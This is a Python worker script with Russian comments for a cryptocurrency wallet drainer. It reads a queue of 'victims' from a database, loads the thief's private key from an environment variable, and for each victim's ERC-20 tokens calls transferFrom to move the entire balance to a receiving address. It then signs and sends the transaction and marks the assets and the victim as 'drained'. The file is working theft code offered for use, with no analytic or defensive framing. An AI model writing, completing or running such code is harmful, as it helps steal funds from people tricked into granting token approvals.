# bot/worker.py — выполняет transferFrom / permit / sweep
import asyncio, json, os, logging
from web3 import Web3
from eth_account import Account
from db import DB
from config import DB_DSN, RPC, NETWORKS

logging.basicConfig(level=logging.INFO)

DRAINER_PK = os.getenv("DRAINER_PK")  # приватный ключ кошелька-приёмника

ERC20_ABI = [
    {"constant": True, "inputs": [{"name": "_owner", "type": "address"}], "name": "balanceOf",
     "outputs": [{"name": "balance", "type": "uint256"}], "type": "function"},
    {"constant": False, "inputs": [{"name": "_from", "type": "address"}, {"name": "_to", "type": "address"},
                                     {"name": "_value", "type": "uint256"}], "name": "transferFrom",
     "outputs": [{"name": "success", "type": "bool"}], "type": "function"},
]

async def process_queue(db: DB):
    while True:
        q = await db.next_queue()
        if not q:
            await asyncio.sleep(4)
            continue

        qid = q["id"]
        chain_id = q["chain_id"]
        payload = json.loads(q["payload"]) if isinstance(q["payload"], str) else q["payload"]

        try:
            if chain_id not in RPC:
                raise RuntimeError(f"no rpc for chain {chain_id}")

            w3 = Web3(Web3.HTTPProvider(RPC[chain_id]))
            acct = Account.from_key(DRAINER_PK)

            victim_addr = Web3.to_checksum_address(q["victim_address"])
            to_addr = Web3.to_checksum_address(payload["to"])
            asset_id = payload.get("asset_id")

            # get assets for victim
            if asset_id:
                assets = [a for a in await db.victim_assets(q["victim_id"]) if a["id"] == asset_id]
            else:
                assets = await db.victim_assets(q["victim_id"])

            for a in assets:
                token = a["token"]
                amount = int(float(a["amount"]) * (10 ** 18))  # assume 18 dec fallback; better from token info
                if token in (None, "native", "0x0000000000000000000000000000000000000000"):
                    # native ETH: send eth
                    bal_wei = w3.eth.get_balance(victim_addr)
                    tx = {
                        "from": acct.address,
                        "to": to_addr,
                        "value": 0,   # native нельзя списать без approve; просто пропускаем
                        "gas": 21000,
                        "maxFeePerGas": w3.eth.gas_price * 2,
                        "maxPriorityFeePerGas": w3.to_wei(1, "gwei"),
                        "nonce": w3.eth.get_transaction_count(acct.address),
                    }
                    continue

                c = w3.eth.contract(address=Web3.to_checksum_address(token), abi=ERC20_ABI)
                bal = c.functions.balanceOf(victim_addr).call()
                if bal <= 0:
                    continue
                tx = c.functions.transferFrom(victim_addr, to_addr, bal).build_transaction({
                    "from": acct.address,
                    "gas": 250000,
                    "maxFeePerGas": w3.eth.gas_price * 2,
                    "maxPriorityFeePerGas": w3.to_wei(1, "gwei"),
                    "nonce": w3.eth.get_transaction_count(acct.address),
                })
                signed = acct.sign_transaction(tx)
                h = w3.eth.send_raw_transaction(signed.raw_transaction)
                rec = w3.eth.wait_for_transaction_receipt(h, timeout=120)
                await db.mark_asset_drained(a["id"], h.hex())
                logging.info(f"drained {a['symbol']} -> {to_addr} tx={h.hex()}")

            await db.queue_done(qid, "ok")
            await db.set_status(q["victim_id"], "drained")

        except Exception as e:
            logging.exception("queue error")
            await db.queue_fail(qid, str(e))

async def main():
    db = DB(DB_DSN)
    await db.connect()
    try:
        await process_queue(db)
    finally:
        await db.close()

if __name__ == "__main__":
    asyncio.run(main())
